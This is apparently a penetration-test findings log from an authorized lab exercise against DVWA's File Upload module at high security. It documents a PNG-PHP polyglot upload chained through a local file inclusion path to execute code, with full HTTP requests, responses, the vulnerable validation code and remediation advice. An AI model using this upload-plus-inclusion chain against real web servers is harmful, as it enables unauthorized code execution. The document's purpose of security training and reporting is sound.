# Findings Log — DVWA File Upload, Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: File Upload
- Security level: high
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Image polyglot upload can be executed by chaining into File Inclusion
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/upload/
- Timestamp: 2026-08-18T13:10:21Z
- Description: HIGH validates extension and `getimagesize()`, but still accepts a PNG polyglot with PHP appended. The upload succeeded, and chaining the uploaded file through the HIGH File Inclusion vector caused the embedded PHP to execute.
- Evidence:
  - Command: POST multipart upload `/dvwa/vulnerabilities/upload/?proof=upload-high-20260818b` with `filehigh.png` containing valid PNG bytes plus `<?php echo 'UPLOADHIGH20260818'; ?>`, then GET `/dvwa/vulnerabilities/fi/?page=file://D:/xampp/htdocs/dvwa/hackable/uploads/filehigh.png&proof=upload-high-exec-20260818f`
  - Output: upload succeeded; chained inclusion response contained `UPLOADHIGH20260818`
  - Screenshot: ![File upload high FI chain](evidence/upload-high-fi-chain.png)
  - Request/Response:

HTTP Request
```http
POST /dvwa/vulnerabilities/upload/?proof=upload-high-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=qaqv16h68kuelcovuem47bkvfq; security=high
Content-Type: multipart/form-data; ...

uploaded: filehigh.png
Content-Type: image/png
<valid PNG bytes><?php echo 'UPLOADHIGH20260818'; ?>
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>../../hackable/uploads/filehigh.png succesfully uploaded!</pre>
```

Chained execution request
```http
GET /dvwa/vulnerabilities/fi/?page=file://D:/xampp/htdocs/dvwa/hackable/uploads/filehigh.png&proof=upload-high-exec-20260818f HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=88des97d65meg795pn7me575p1; security=high
```

Chained execution response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
UPLOADHIGH20260818<!DOCTYPE html>
```
- Why these exchanges prove the finding: the file passed upload validation, was stored, and later executed when included through the chained FI path.
- Impact: Code execution is still reachable by chaining two individually weak controls.
- Remediation: Re-encode uploads before storage, store them outside the web root, and ensure included content can never be attacker-supplied.
- Vulnerable code:

```php
if( ( strtolower( $uploaded_ext ) == "jpg" || strtolower( $uploaded_ext ) == "jpeg" || strtolower( $uploaded_ext ) == "png" ) &&
    ( $uploaded_size < 100000 ) &&
    getimagesize( $uploaded_tmp ) ) {
```
- Why it is vulnerable: the file is only validated as an image, not sanitized, and remains available for later inclusion as executable PHP-bearing content.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\upload\source\high.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\fi\source\high.php`
